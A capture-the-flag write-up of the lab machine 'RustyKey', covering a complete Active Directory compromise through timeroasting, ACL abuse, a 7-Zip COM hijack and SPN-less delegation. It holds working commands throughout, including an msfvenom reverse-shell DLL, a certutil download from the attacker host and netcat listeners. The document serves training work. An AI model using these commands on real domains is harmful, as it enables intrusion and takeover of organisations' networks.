# RustyKey Writeup

## Machine Information

| Machine | RustyKey |
|---|---|
| OS | Windows Server 2019 (Build 17763) |
| Difficulty | Hard |
| Target | 10.129.232.127 (`DC.rustykey.htb`) |


> [!Note]
> brainfrucvkk

---

## Enumeration

### Nmap and Clock Skew

I was given `rr.parker / 8#t5HE8L!W3A`. Nmap showed a single Domain Controller with DNS, Kerberos, RPC, LDAP, SMB, WinRM, and ADWS.

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: rustykey.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
| smb2-time: date: 2026-12-21T13:05:58
|_clock-skew: 7h58m15s
```

The DC clock was almost eight hours ahead of my machine at first, so NTLM SMB auth with `rr.parker` returned `STATUS_NOT_SUPPORTED` and Kerberos returned `KRB_AP_ERR_SKEW`. I fixed the offset with `ntpdate`, but since the clock kept drifting during the engagement I eventually switched to `faketime -f "+1h"` (later `+8h` on the initial sync), which kept every Impacket and bloodyAD call aligned with the KDC.

```bash
sudo ntpdate -u $ip
getTGT.py rustykey.htb/rr.parker:'8#t5HE8L!W3A' -dc-ip $ip
export KRB5CCNAME=rr.parker.ccache
nxc smb dc.rustykey.htb --use-kcache --shares
```

`NTLM:False` confirmed the domain had NTLM disabled, so everything from that point on had to go through Kerberos. Only the default shares (`ADMIN$`, `C$`, `IPC$`, `NETLOGON`, `SYSVOL`) were available and nothing useful was in them.

![Clock skew troubleshooting and Kerberos sync](./images/ntp_v3.png)
![Faketime usage to keep Kerberos aligned](./images/faketime.png)

### Timeroasting (UDP 123)

Since the SMB side was empty, I checked UDP and found port `123/udp` open on the DC. That pointed straight at **Timeroasting**, where Windows NTP responds to unauthenticated `NTP` requests with an MD5-based response derived from the machine/trust account's NT hash.

```bash
sudo nmap -Pn $ip -sUV -v -n -p123
faketime -f "+8h" nxc smb dc.rustykey.htb -u rr.parker -p '8#t5HE8L!W3A' -k -M timeroast
```

I got a list of `$sntp-ms$...` hashes tied to RIDs. After cleaning the output and fixing the wordlist encoding to `latin-1` in the cracker script, hashcat mode `31300` recovered one plaintext password for RID `1125`.

```bash
awk -F 'DC' '{print $2}' timeroast.hash > cleantime.hash
hashcat -m 31300 -a 0 cleantime.hash /opt/rockyou.txt --username
# Cracked RID 1125 password: Rusty88!
```

![Timeroast hashes from the DC](./images/timeroast.png)
![Cracked Timeroast machine password](./images/cracked.png)

I resolved RID `1125` with `lookupsid.py` and it was `RUSTYKEY\IT-Computer3$`. I then ran BloodHound as that machine account.

```bash
lookupsid.py -k -no-pass -target-ip $ip dc.rustykey.htb
bloodhound-python -d rustykey.htb -u 'IT-Computer3$' -p 'Rusty88!' -c all -ns $ip -k
```

## Initial Foothold

### ACL Chain from `IT-Computer3$`

In BloodHound, `IT-Computer3$` had an **AddSelf** right on `HelpDesk`. `HelpDesk` in turn had **ForceChangePassword** over `bb.morgan`, `ee.reed`, and `dd.ali`, plus **AddMember** over `Protected Objects`, which was itself nested inside `Protected Users`.

![AddSelf from IT-Computer3$ to HelpDesk](./images/addself.png)
![HelpDesk ForceChangePassword and AddMember edges](./images/helpdesk_dacl.png)
![AddMember edge into Protected Objects](./images/addmember.png)

I added the machine account to `HelpDesk`, then requested a **fresh TGT** before doing anything that required the new group membership. This mattered: a Kerberos TGT embeds the group SIDs in its PAC, and a TGS copies that PAC rather than re-querying group membership, so reusing the old ccache would leave the `HelpDesk` SID missing and cause LDAP writes to be denied.

```bash
KRB5CCNAME='IT-Computer3$.old.ccache' faketime -f "+1h" bloodyad \
  --host dc.rustykey.htb -d rustykey.htb -k add groupMember HelpDesk 'IT-Computer3$'
faketime -f "+1h" getTGT.py "rustykey.htb/IT-Computer3\$:Rusty88!" -dc-ip $ip
```

With the fresh ticket I forced a password change for `bb.morgan` and removed the `IT` group from `Protected Objects`. That removal was mandatory: `bb.morgan` belongs to `IT`, which was nested in `PROTECTED OBJECTS` > `PROTECTED USERS`. Members of `Protected Users` are restricted to Kerberos AES and cannot use NTLM or RC4, and this domain's pre-authentication was still using RC4, so `getTGT.py` initially failed with `KDC_ERR_ETYPE_NOSUPP`. Removing `IT` from `Protected Objects` cleared the restriction.

```bash
KRB5CCNAME='IT-Computer3$.ccache' faketime -f "+1h" bloodyad \
  --host dc.rustykey.htb -d rustykey.htb -k set password bb.morgan 'Password123!'
faketime -f "+1h" getTGT.py "rustykey.htb/bb.morgan:Password123!" -dc-ip $ip
# KDC_ERR_ETYPE_NOSUPP before removing IT from Protected Objects
KRB5CCNAME='IT-Computer3$.ccache' faketime -f "+1h" bloodyad \
  --host dc.rustykey.htb -d rustykey.htb -k remove groupMember 'Protected Objects' IT
```

![Nested IT > Protected Objects > Protected Users path](./images/IT.png)
![Protected Users restriction view](./images/protected_user.png)

With `bb.morgan.ccache` I connected over WinRM using Kerberos and read `user.txt`.

```bash
KRB5CCNAME=bb.morgan.ccache faketime -f "+1h" evil-winrm-py -i dc.rustykey.htb --kerberos
type C:\Users\bb.morgan\Desktop\user.txt
# 9503519b4154be16ef9fb4ecad51692c
```

![User flag and bb.morgan privileges](./images/user.png)

---

## Privilege Escalation

### GPO Enumeration > 7-Zip Shell Extension

As `bb.morgan` I enumerated SYSVOL policies and found `GptTmpl.inf` under the Default Domain Policy. `SeDenyNetworkLogonRight` included `Support`, `DelegationManager`, and `DC$`, while `SeInteractiveLogonRight` included `Support` and `DelegationManager` those users could only log on interactively, not over the network. Second, the `[Registry Keys]` section contained an SDDL string granting `KA` (KEY_ALL_ACCESS) on `MACHINE\SOFTWARE\Classes\CLSID\{23170F69-40C1-278A-1000-000100020000}` to SID `...-1132`, which is `RUSTYKEY\Support`.

```powershell
ls "\\dc.rustykey.htb\SYSVOL\rustykey.htb\Policies"
type "\\dc.rustykey.htb\SYSVOL\rustykey.htb\Policies\{6AC1786C-016F-11D2-945F-00C04fB984F9}\MACHINE\Microsoft\Windows NT\SecEdit\GptTmpl.inf"
```

I decoded the SDDL with PowerView's `ConvertFrom-SddlString`, confirming `RUSTYKEY\Support` had FullControl on that key. Querying the key showed it was the **7-Zip Shell Extension**, with `InprocServer32` pointing to `C:\Program Files\7-Zip\7-zip.dll` the DLL Windows Explorer loads when the 7-Zip context menu is invoked.

```powershell
Import-Module .\powerview.ps1
$sddl = "D:PAR(A;CI;KR;;;S-1-15-2-1)(A;CIIO;KA;;;CO)(A;CI;KA;;;S-1-5-21-3316070415-896458127-4139322052-1132)(A;CI;KA;;;SY)(A;CI;KA;;;BA)(A;CI;KR;;;BU)"
(ConvertFrom-SddlString $sddl).DiscretionaryAcl
reg query "HKLM\SOFTWARE\Classes\CLSID\{23170F69-40C1-278A-1000-000100020000}\InprocServer32"
```

![User rights including SeDenyNetworkLogonRight](./images/Se_Interactive.png)
![SDDL string from GptTmpl.inf](./images/SSDL.png)
![Converted SDDL showing Support FullControl](./images/ssdl_convert.png)
![ACL on InprocServer32](./images/get_acl.png)
![7-Zip Shell Extension CLSID value](./images/7-zip.png)
![InprocServer32 pointing to 7-zip.dll](./images/inprocserver.png)

On `bb.morgan`'s Desktop there was also an `internal.pdf` memo from `bb.morgan` to `support-team`, describing temporary "extended access" for archiving utilities and "registry-level adjustments" related to "context menu actions" matching the GPO finding and confirming this was the intended path.

### Getting an Interactive Shell as `ee.reed`

Because `Support` is denied network logon, WinRM as `ee.reed` was out. I removed `Support` from `Protected Objects`, forced `ee.reed`'s password via HelpDesk, and used **RunasCs** with `LOGON32_LOGON_INTERACTIVE` (type 2, its default) from the `bb.morgan` WinRM session to spawn a PowerShell reverse shell as `ee.reed`.

```bash
KRB5CCNAME='IT-Computer3$.ccache' faketime -f "+1h" bloodyad \
  --host dc.rustykey.htb -d rustykey.htb -k remove groupMember 'Protected Objects' Support
KRB5CCNAME='IT-Computer3$.ccache' faketime -f "+1h" bloodyad \
  --host dc.rustykey.htb -d rustykey.htb -k set password ee.reed 'Password123!'
```

```powershell
.\RunasCs.exe ee.reed 'Password123!' powershell.exe -r 10.10.15.222:9090
```

```
nc -nvlp 9090
PS C:\Windows\system32> whoami
rustykey\ee.reed
```

![RunasCs interactive logon as ee.reed](./images/ee_reed_runas.png)

### Why My First Callback Attempt Failed

I built a `windows/x64/shell_reverse_tcp` DLL with msfvenom, uploaded it to `C:\windows\tasks\rev.dll`, and pointed `InprocServer32` at it but waiting on port `9999` produced nothing. Three separate issues were stacking on top of each other.

The first and most important one is that **editing `InprocServer32` only registers the payload it does not load it**. A DLL under `InprocServer32` is loaded only when some process actually instantiates that CLSID, and here the intended trigger is a **simulated `mm.turner` user opening Windows Explorer and invoking the 7-Zip context menu roughly one minute later**. Sitting on a listener with nothing triggering the COM object will never produce a shell.

Second, the machine runs **cleanup scripts** that periodically revert changed passwords, group memberships, and the registry value back to `C:\Program Files\7-Zip\7-zip.dll`. A one-shot `reg add` gets undone before the simulated user acts, so I needed a short loop continuously re-writing the registry value while waiting.

Third, files uploaded by `bb.morgan` were not readable by `ee.reed`, so a DLL or script written from the WinRM session failed silently with `Access to the path ... is denied` when `ee.reed` tried to use it. I granted `Everyone:(RX)` on the DLL and `Support:(RX)` on the helper batch file, and I kept the batch file CRLF-terminated because LF-only `.bat` files were skipped by `cmd.exe`.

### Catching `mm.turner`

I generated the DLL, uploaded it as `C:\windows\tasks\rev_bb.dll`, granted read access to everyone, and ran a CRLF batch loop as `ee.reed` via RunasCs to keep the registry pointing at it.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.15.222 LPORT=9999 -f dll -o rev.dll
```

```powershell
certutil -urlcache -split -f http://10.10.15.222:8000/rev.dll C:\windows\tasks\rev_bb.dll
icacls C:\windows\tasks\rev_bb.dll /grant Everyone:"(RX)"
C:\windows\tasks\RunasCs.exe ee.reed 'Password123!' "cmd /c C:\windows\tasks\keep3.bat" -p -t 0
```
inside keep3.bat file
```powershell
@echo off
:loop
reg add "HKLM\SOFTWARE\Classes\CLSID\{23170F69-40C1-278A-1000-000100020000}\InprocServer32" /ve /t REG_SZ /d "C:\windows\tasks\rev_bb.dll" /f >nul
ping -n 2 127.0.0.1 >nul
goto loop
```

and wait

```
nc -nvlp 9999
Microsoft Windows [Version 10.0.17763.7434]
C:\Windows> whoami
rustykey\mm.turner
```

The callback arrived as `rustykey\mm.turner` the simulated user whose Explorer loaded the hijacked shell extension.

### SPN-less RBCD to `backupadmin`

In BloodHound, `mm.turner` was a member of `DELEGATIONMANAGER`, which held **AddAllowedToAct** over `DC$`. Normally I would create a new machine account and configure Resource-Based Constrained Delegation, but `MachineAccountQuota` was `0`, so I could not add one.

![DelegationManager group listing](./images/deleg_manager.png)
![mm.turner AddAllowedToAct edge to DC$](./images/turner_dacl.png)
![MachineAccountQuota 0](./images/maq_and_find_deleg.png)

The workaround is an **SPN-less RBCD** attack using a user account I already controlled: `dd.ali`, whose password I could reset through HelpDesk. From the `mm.turner` shell I set `DC$`'s `PrincipalsAllowedToDelegateToAccount` to `dd.ali`.

```powershell
powershell -c "Import-Module activedirectory; Set-ADComputer DC -PrincipalsAllowedToDelegateToAccount dd.ali"
# Get-ADComputer DC -Properties PrincipalsAllowedToDelegateToAccount
# CN=dd.ali,OU=Users,OU=Finance,DC=rustykey,DC=htb
```

I then reset `dd.ali`'s password through HelpDesk, requested a TGT for `dd.ali`, and extracted the **Ticket Session Key** from that TGT with `describeTicket.py`. Setting that session key as `dd.ali`'s NT hash with `changepasswd.py` lets the KDC treat my U2U/S4U2self request as valid without knowing the real password.

```bash
KRB5CCNAME='IT-Computer3$.ccache' faketime -f "+1h" bloodyad \
  --host dc.rustykey.htb -d rustykey.htb -k set password dd.ali 'Password123!'
faketime -f "+1h" getTGT.py "rustykey.htb/dd.ali:Password123!" -dc-ip $ip
KRB5CCNAME=dd.ali.ccache describeTicket.py dd.ali.ccache | grep 'Session Key'
# Ticket Session Key : fdb7d6b35e85edafca3c1b58bfde557b
KRB5CCNAME=dd.ali.ccache faketime -f "+1h" changepasswd.py \
  'rustykey.htb/dd.ali:Password123!'@dc.rustykey.htb -k -newhash fdb7d6b35e85edafca3c1b58bfde557b
```

I could not impersonate `Administrator` because that account is marked sensitive / cannot be delegated. `backupadmin`, however, was in `Enterprise Admins` with `adminCount=True` and DCSync rights. I impersonated `backupadmin` via `S4U2self + U2U` and `S4U2Proxy`.

```bash
KRB5CCNAME=dd.ali.ccache faketime -f "+1h" getST.py -u2u \
  -impersonate backupadmin -spn "host/dc.rustykey.htb" -k -no-pass 'rustykey.htb/dd.ali'
# [*] Impersonating backupadmin
# [*] Requesting S4U2self + U2U
# [*] Requesting S4U2Proxy
# [*] Saving ticket in backupadmin@host_dc.rustykey.htb@RUSTYKEY.HTB.ccache
```

## Root

I used the delegated service ticket with `wmiexec.py` and read the root flag.

```bash
KRB5CCNAME='backupadmin@host_dc.rustykey.htb@RUSTYKEY.HTB.ccache' \
  faketime -f "+1h" wmiexec.py -k -no-pass backupadmin@dc.rustykey.htb
C:\> whoami
rustykey\backupadmin
C:\> type C:\Users\Administrator\Desktop\root.txt
9cdf3d6916a89076d11f59e1a9d4d4e7
```

---

## Lessons Learned

- **A TGT carries group membership in its PAC.** After adding `IT-Computer3$` to `HelpDesk`, I had to request a fresh TGT before the new `HelpDesk` rights took effect; otherwise `set password` failed with a generic permission error.
- **Protected Users blocks RC4, not just NTLM.** `KDC_ERR_ETYPE_NOSUPP` on a password reset was caused by `IT` being nested in `PROTECTED OBJECTS` > `PROTECTED USERS`; removing that nested group restored AES/RC4 pre-authentication.
- **Registry COM hijacks need a trigger.** Pointing `InprocServer32` at a malicious DLL does nothing until a process instantiates that CLSID; the simulated interactive user invoking the 7-Zip context menu was the real trigger.
- **Cleanup scripts are part of the puzzle.** Passwords, group memberships, and registry values reverted on a short interval, so maintaining state with a loop while waiting for the trigger was as important as getting the initial write.
- **File ACLs can silently kill a payload.** Files uploaded by one user were unreadable by another, so granting `Everyone:(RX)` on the DLL and `Support:(RX)` on the helper script was required.
- **SPN-less RBCD bypasses `MachineAccountQuota = 0`.** When I control any user account and have `AddAllowedToAct` on the DC, setting `PrincipalsAllowedToDelegateToAccount` to that user plus the TGT session-key trick gives full S4U2self/U2U/S4U2proxy delegation without a new machine account.
- **Pick a delegatable privileged target.** `Administrator` was marked not delegatable, but `backupadmin` was not, and it carried Enterprise Admin / DCSync privileges.

---

## Tools & References

| Tool | Purpose |
|---|---|
| nmap | TCP/UDP port and service discovery, SMB clock skew check |
| ntpdate, faketime | Kerberos clock synchronization and offset emulation |
| getTGT.py | Kerberos TGT acquisition for Impacket workflows |
| nxc | Kerberos SMB/LDAP enumeration, Timeroast, GPO privilege extraction, MAQ check |
| hashcat | Timeroast `$sntp-ms$` hash cracking (mode 31300) |
| lookupsid.py | RID-to-account resolution for Timeroast targets |
| bloodhound-python | AD ACL and group membership enumeration |
| bloodyAD | AD ACL abuse (AddSelf, AddMember/remove, ForceChangePassword) |
| evil-winrm-py | Kerberos WinRM shell |
| RunasCs | Interactive logon (`LogonUser`) as a user denied network logon |
| msfvenom | Reverse-shell DLL generation |
| certutil, icacls | DLL download and file permission management |
| nc | Reverse shell listeners |
| PowerShell (ActiveDirectory, PowerView) | SDDL decoding, RBCD `Set-ADComputer` |
| describeTicket.py, changepasswd.py, getST.py | Session key extraction, hash-based password change, U2U/S4U delegation ticket |

**References:**
- [Timeroast: Abusing Windows NTP Authentication](https://github.com/SecuringTheStack/timeroast)
- [Protected Users Security Group in Windows Server (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [RunasCs (Antonio Coco)](https://github.com/antonioCoco/RunasCs)
- [Resource-Based Constrained Delegation and SPN-less attacks (Elad Shamir / Harmj0y)](https://www.harmj0y.net/blog/redteaming/not-a-security-boundary-breaking-forest-trusts/)
- [Impacket examples](https://github.com/fortra/impacket/tree/master/examples)
